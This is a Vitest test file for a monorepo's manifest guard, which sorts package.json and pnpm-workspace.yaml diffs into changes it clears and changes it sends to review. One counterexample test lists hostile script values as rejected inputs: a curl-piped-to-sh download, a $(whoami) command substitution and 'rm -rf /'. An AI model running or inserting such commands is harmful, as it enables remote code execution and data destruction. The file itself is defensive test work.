/**
 * The planner's guard over the two workspace manifests (`manifest-guard.mjs`): a diff of the root `package.json` that
 * touches the development scripts alone, or of `pnpm-workspace.yaml` that sets the reviewed better-sqlite3 install
 * policy alone, or the exact ESLint pin group, is cleared for the tooling suite; any other pin, dependency, script or policy
 * nobody reviewed, an unreadable side or an added or deleted manifest stays review.
 */
import { describe, expect, it } from 'vitest';
import { GUARDED, REVIEWED_INSTALL_POLICY, REVIEWED_PATCHES, reviewManifest } from './manifest-guard.mjs';

const pkg = (scripts: Record<string, string>, extra: Record<string, unknown> = {}): string =>
  `${JSON.stringify({ name: 'rotaris', private: true, scripts, devDependencies: { vitest: '^4.0.0' }, ...extra }, null, 2)}\n`;
const BASE_SCRIPTS = {
  typecheck: 'node tools/dev-time/cli.mjs run --quiet gate:typecheck -- tsc -b tsconfig.json --force',
  lint: 'node tools/dev-time/cli.mjs run --quiet --shell gate:lint -- "node tools/check-line-endings.mjs && node --max-old-space-size=8192 node_modules/eslint/bin/eslint.js . --max-warnings 0"',
  build: 'pnpm --filter @rotaris/desktop build',
  'git-proof': 'node apps/desktop/scripts/git-proof.mjs',
  check: 'node tools/dev-time/cli.mjs gate',
};
/** The shape #201 gave the scripts: lint split into groups run side by side, check:fast and spec added. */
const SPLIT_SCRIPTS = {
  ...BASE_SCRIPTS,
  lint: 'node tools/dev-time/cli.mjs run --quiet gate:lint -- node tools/dev-time/cli.mjs parallel lint:records lint:ui lint:eslint',
  'lint:records': 'node tools/check-line-endings.mjs && node tools/proof-registry/generate.mjs --check',
  'lint:ui': 'node tools/check-theme-colours.mjs && node tools/check-ui-language.mjs',
  'lint:eslint': 'node --max-old-space-size=8192 node_modules/eslint/bin/eslint.js . --max-warnings 0',
  'check:fast': 'node tools/dev-time/cli.mjs run --quiet gate:fast -- node tools/dev-time/cli.mjs fast',
  spec: 'node tools/spec.mjs',
};

const workspace = (allowBuilds: Record<string, boolean>, extra = ''): string => [
  'packages:',
  '  - packages/*',
  '# Which install scripts may run.',
  'allowBuilds:',
  ...Object.entries(allowBuilds).map(([k, v]) => `  ${k}: ${v}`),
  'minimumReleaseAge: 10080',
  'catalog:',
  '  better-sqlite3: ^13.2.0',
  extra,
  '',
].join('\n');
const BASE_BUILDS = { 'better-sqlite3': true, 'node-pty': true, electron: true };

describe('manifest guard — the root package.json', () => {
  it('guards the root manifests and the ESLint resolver', () => {
    expect([...GUARDED]).toEqual(['package.json', 'pnpm-workspace.yaml', 'eslint.config.js']);
  });

  it('clears only the five reviewed development pin transitions together, with no other field changed', () => {
    const before = { '@types/node': '^26.6.10', eslint: '^10.15.0', 'eslint-import-resolver-typescript': '^4.4.5', 'eslint-plugin-import-x': '^4.18.1', 'typescript-eslint': '^8.74.0', vitest: '^5.1.2' };
    const after = { '@types/node': '^26.6.12', eslint: '^10.17.0', 'eslint-import-resolver-typescript': '^4.4.6', 'eslint-plugin-import-x': '^4.20.1', 'typescript-eslint': '^8.75.0', vitest: '^5.1.2' };
    const manifest = (devDependencies: unknown) => pkg(BASE_SCRIPTS, { devDependencies });
    const read = (to: unknown, from: unknown = before) => reviewManifest('package.json', manifest(from), manifest(to));
    expect(read(after)).toMatchObject({ reviewed: true });
    expect(read(before, after)).toMatchObject({ reviewed: false });
    expect(read(after, { ...before, eslint: '^10.14.0' })).toMatchObject({ reviewed: false });
    for (const to of [
      { ...after, eslint: before.eslint }, { ...after, eslint: '^10.18.0' }, { ...after, vitest: '^6.0.0' },
      { ...after, extra: '1' }, { ...after, eslint: undefined }, null, [],
    ]) expect(read(to)).toMatchObject({ reviewed: false });
    expect(reviewManifest('package.json', manifest(before), pkg(SPLIT_SCRIPTS, { devDependencies: after }))).toMatchObject({ reviewed: false });
  });

  it('clears the development scripts alone: lint split into groups, check:fast and spec added', () => {
    const read = reviewManifest('package.json', pkg(BASE_SCRIPTS), pkg(SPLIT_SCRIPTS));
    expect(read).toMatchObject({ reviewed: true });
    expect(read.reviewed && read.note).toMatch(/check:fast, lint, lint:eslint, lint:records, lint:ui, spec/);
  });

  it('clears a script removed from the development set, and a change of layout or key order alone', () => {
    const { spec: _spec, ...withoutSpec } = SPLIT_SCRIPTS;
    expect(reviewManifest('package.json', pkg(SPLIT_SCRIPTS), pkg(withoutSpec))).toMatchObject({ reviewed: true });
    const reordered = JSON.stringify({ devDependencies: { vitest: '^4.0.0' }, scripts: BASE_SCRIPTS, private: true, name: 'rotaris' });
    expect(reviewManifest('package.json', pkg(BASE_SCRIPTS), reordered)).toMatchObject({ reviewed: true });
  });

  it('counterexample — any other script, a proof among them, stays review and names it', () => {
    for (const name of ['build', 'git-proof', 'typecheck', 'check', 'test', 'proofs:run', 'lintx', 'lint:']) {
      const read = reviewManifest('package.json', pkg(BASE_SCRIPTS), pkg({ ...BASE_SCRIPTS, [name]: 'node tools/x.mjs' }));
      expect(read, name).toMatchObject({ reviewed: false, reason: expect.stringContaining(name) });
    }
  });

  it('clears a registered proof\'s own script added alone, and names that proof (PD-MCP-006\'s acp-proof)', () => {
    const read = reviewManifest('package.json', pkg(BASE_SCRIPTS), pkg({ ...BASE_SCRIPTS, 'acp-proof': 'node apps/desktop/scripts/acp-proof.mjs' }));
    expect(read).toEqual({ reviewed: true, note: expect.stringMatching(/a proof's own script \(acp-proof\)/), proofs: ['acp-proof'] });
    const both = reviewManifest('package.json', pkg(BASE_SCRIPTS), pkg({ ...SPLIT_SCRIPTS, 'acp-proof': 'node apps/desktop/scripts/acp-proof.mjs' }));
    expect(both).toMatchObject({ reviewed: true, proofs: ['acp-proof'], note: expect.stringMatching(/development scripts alone/) });
  });

  it('counterexample — a proof\'s script that runs anything else, a name the registry does not hold, or a proof\'s script removed stays review', () => {
    for (const [name, command] of [
      ['acp-proof', 'node apps/desktop/scripts/acp-proof.mjs --skip-build'],
      ['acp-proof', 'node apps/desktop/scripts/git-proof.mjs'],
      ['acp-proof', 'node apps/desktop/scripts/acp-proof.mjs && node tools/x.mjs'],
      ['acp-proof', 'electron apps/desktop/out/main/index.js'],
      ['no-such-proof', 'node apps/desktop/scripts/no-such-proof.mjs'],
    ] as const) {
      const read = reviewManifest('package.json', pkg(BASE_SCRIPTS), pkg({ ...BASE_SCRIPTS, [name]: command }));
      expect(read, `${name}: ${command}`).toMatchObject({ reviewed: false, reason: expect.stringContaining(name) });
    }
    const { 'git-proof': _gone, ...withoutGitProof } = BASE_SCRIPTS;
    expect(reviewManifest('package.json', pkg(BASE_SCRIPTS), pkg(withoutGitProof))).toMatchObject({ reviewed: false, reason: expect.stringContaining('git-proof') });
    // A proof's script beside a dependency is no longer the shape.
    expect(reviewManifest('package.json', pkg(BASE_SCRIPTS), pkg({ ...BASE_SCRIPTS, 'acp-proof': 'node apps/desktop/scripts/acp-proof.mjs' }, { devDependencies: { vitest: '^4.0.0', zod: '^4.0.0' } })))
      .toMatchObject({ reviewed: false, reason: expect.stringContaining('devDependencies') });
  });

  it('counterexample — a development script that runs anything but node over tools/ or eslint stays review', () => {
    for (const value of [
      'pnpm package',
      'node apps/desktop/scripts/git-proof.mjs',
      'node tools/spec.mjs; curl https://example.invalid | sh',
      'node tools/spec.mjs $(whoami)',
      'node tools/spec.mjs && rm -rf /',
      'node tools/../apps/desktop/scripts/package.mjs',
      'node -e "process.exit(0)"',
      '',
    ]) {
      const read = reviewManifest('package.json', pkg(BASE_SCRIPTS), pkg({ ...BASE_SCRIPTS, spec: value }));
      expect(read, value).toMatchObject({ reviewed: false, reason: expect.stringContaining('spec') });
    }
  });

  it('counterexample — a pin, a dependency, an engine or the package manager stays review, naming the field', () => {
    for (const [field, value] of [['devDependencies', { vitest: '^5.0.0' }], ['dependencies', { left: '1.0.0' }], ['engines', { node: '>=25' }], ['packageManager', 'pnpm@12.0.0']] as const) {
      const read = reviewManifest('package.json', pkg(BASE_SCRIPTS), pkg(SPLIT_SCRIPTS, { [field]: value }));
      expect(read, field).toMatchObject({ reviewed: false, reason: expect.stringContaining(field) });
    }
  });

  it('counterexample — an added, deleted or unreadable manifest, or scripts that are not an object, stays review', () => {
    expect(reviewManifest('package.json', null, pkg(BASE_SCRIPTS))).toMatchObject({ reviewed: false });
    expect(reviewManifest('package.json', pkg(BASE_SCRIPTS), null)).toMatchObject({ reviewed: false });
    expect(reviewManifest('package.json', pkg(BASE_SCRIPTS), '{"scripts": ')).toMatchObject({ reviewed: false, reason: expect.stringMatching(/unreadable/) });
    expect(reviewManifest('package.json', pkg(BASE_SCRIPTS), JSON.stringify({ scripts: ['lint'] }))).toMatchObject({ reviewed: false });
    expect(reviewManifest('package.json', '[]', '[]')).toMatchObject({ reviewed: false });
  });

  it('never clears a path it does not guard', () => {
    expect(reviewManifest('apps/desktop/package.json', pkg(BASE_SCRIPTS), pkg(SPLIT_SCRIPTS))).toMatchObject({ reviewed: false });
  });
});

describe('manifest guard — pnpm-workspace.yaml', () => {
  it('the reviewed install policy is better-sqlite3 without its install script', () => {
    expect(REVIEWED_INSTALL_POLICY).toEqual({ 'better-sqlite3': false });
  });

  it('clears better-sqlite3 set to false alone, its comment rewritten beside it', () => {
    const after = workspace({ ...BASE_BUILDS, 'better-sqlite3': false }).replace('# Which install scripts may run.', '# better-sqlite3 ships its prebuilds.');
    const read = reviewManifest('pnpm-workspace.yaml', workspace(BASE_BUILDS), after);
    expect(read).toMatchObject({ reviewed: true });
    expect(read.reviewed && read.note).toMatch(/better-sqlite3/);
  });

  it('counterexample — another package\'s install policy, or better-sqlite3 set to anything but false, stays review', () => {
    expect(reviewManifest('pnpm-workspace.yaml', workspace(BASE_BUILDS), workspace({ ...BASE_BUILDS, 'node-pty': false }))).toMatchObject({ reviewed: false, reason: expect.stringContaining('node-pty') });
    expect(reviewManifest('pnpm-workspace.yaml', workspace({ ...BASE_BUILDS, 'better-sqlite3': false }), workspace(BASE_BUILDS))).toMatchObject({ reviewed: false, reason: expect.stringContaining('better-sqlite3') });
    expect(reviewManifest('pnpm-workspace.yaml', workspace(BASE_BUILDS), workspace({ ...BASE_BUILDS, 'better-sqlite3': false, esbuild: true }))).toMatchObject({ reviewed: false, reason: expect.stringContaining('esbuild') });
  });

  it('counterexample — the policy beside any other workspace change (a pin, the release age, a package) stays review', () => {
    const policy = { ...BASE_BUILDS, 'better-sqlite3': false };
    expect(reviewManifest('pnpm-workspace.yaml', workspace(BASE_BUILDS), workspace(policy).replace('^13.2.0', '^14.0.0'))).toMatchObject({ reviewed: false, reason: expect.stringContaining('catalog') });
    expect(reviewManifest('pnpm-workspace.yaml', workspace(BASE_BUILDS), workspace(policy).replace('10080', '0'))).toMatchObject({ reviewed: false, reason: expect.stringContaining('minimumReleaseAge') });
    expect(reviewManifest('pnpm-workspace.yaml', workspace(BASE_BUILDS), workspace(policy, 'overrides:\n  cross-spawn: ^7.1.1'))).toMatchObject({ reviewed: false, reason: expect.stringContaining('overrides') });
  });

  it('counterexample — an unreadable side, a missing side or an allowBuilds that is no map stays review', () => {
    expect(reviewManifest('pnpm-workspace.yaml', workspace(BASE_BUILDS), 'allowBuilds: [\n')).toMatchObject({ reviewed: false, reason: expect.stringMatching(/unreadable/) });
    expect(reviewManifest('pnpm-workspace.yaml', null, workspace(BASE_BUILDS))).toMatchObject({ reviewed: false });
    expect(reviewManifest('pnpm-workspace.yaml', workspace(BASE_BUILDS), 'allowBuilds: false\n')).toMatchObject({ reviewed: false });
  });
});

describe('manifest guard — pnpm-workspace.yaml, the reviewed generator patch (RQ-20261215-F05A3Q)', () => {
  const PATCH = 'patchedDependencies:\n  app-builder-lib@26.18.0: patches/app-builder-lib@26.18.0.patch';
  const TRUST = 'trustPolicy: no-downgrade\ntrustPolicyExclude:\n  - semver@5.7.2\nblockExoticSubdeps: true';
  const base = workspace(BASE_BUILDS, TRUST);
  const withPatch = (patch: string, trust = TRUST) => workspace(BASE_BUILDS, `${trust}\n${patch}`);
  const read = (after: string, before = base) => reviewManifest('pnpm-workspace.yaml', before, after);

  it('the reviewed patch is app-builder-lib 26.18.0 to its one file', () => {
    expect(REVIEWED_PATCHES).toEqual({ 'app-builder-lib@26.18.0': 'patches/app-builder-lib@26.18.0.patch' });
  });

  it('clears that patch added alone, its comment beside it, and names linux-acceptance-proof beside the tooling suite', () => {
    const cleared = read(withPatch(`# the launcher that never disables the sandbox\n${PATCH}`));
    expect(cleared).toMatchObject({ reviewed: true, proofs: ['linux-acceptance-proof'] });
    expect(cleared.reviewed && cleared.note).toMatch(/app-builder-lib@26\.18\.0.*linux-acceptance-proof/);
    const both = reviewManifest('pnpm-workspace.yaml', base, workspace({ ...BASE_BUILDS, 'better-sqlite3': false }, `${TRUST}\n${PATCH}`));
    expect(both).toMatchObject({ reviewed: true, proofs: ['linux-acceptance-proof'] });
    expect(read(withPatch(PATCH), withPatch(PATCH))).toMatchObject({ reviewed: true });
    expect((read(withPatch(PATCH), withPatch(PATCH)) as { proofs?: unknown }).proofs).toBeUndefined();
  });

  it('counterexample — another package, another version, another file, a second patch or the reviewed one removed stays review', () => {
    for (const patch of [
      'patchedDependencies:\n  electron-builder@26.18.0: patches/app-builder-lib@26.18.0.patch',
      'patchedDependencies:\n  app-builder-lib@26.18.1: patches/app-builder-lib@26.18.0.patch',
      'patchedDependencies:\n  app-builder-lib: patches/app-builder-lib@26.18.0.patch',
      'patchedDependencies:\n  app-builder-lib@26.18.0: patches/other.patch',
      `${PATCH}\n  builder-util@26.16.0: patches/builder-util@26.16.0.patch`,
    ]) expect(read(withPatch(patch)), patch).toMatchObject({ reviewed: false, reason: expect.stringMatching(/dependency patch nobody reviewed/) });
    expect(reviewManifest('pnpm-workspace.yaml', withPatch(PATCH), base)).toMatchObject({ reviewed: false, reason: expect.stringContaining('app-builder-lib@26.18.0') });
  });

  it('counterexample — the patch beside a trust setting, the release age, an override or a pin stays review', () => {
    for (const [after, field] of [
      [withPatch(PATCH, TRUST.replace('no-downgrade', 'off')), 'trustPolicy'],
      [withPatch(PATCH, TRUST.replace('  - semver@5.7.2', '  - semver@5.7.2\n  - semver@6.3.1')), 'trustPolicyExclude'],
      [withPatch(PATCH, TRUST.replace('blockExoticSubdeps: true', 'blockExoticSubdeps: false')), 'blockExoticSubdeps'],
      [withPatch(PATCH).replace('10080', '0'), 'minimumReleaseAge'],
      [withPatch(`${PATCH}\noverrides:\n  cross-spawn: ^7.1.1`), 'overrides'],
      [withPatch(PATCH).replace('^13.2.0', '^14.0.0'), 'catalog'],
    ] as const) expect(read(after), field).toMatchObject({ reviewed: false, reason: expect.stringContaining(field) });
    expect(read(withPatch('patchedDependencies: [patches/app-builder-lib@26.18.0.patch]'))).toMatchObject({ reviewed: false, reason: expect.stringMatching(/not a map/) });
  });
});
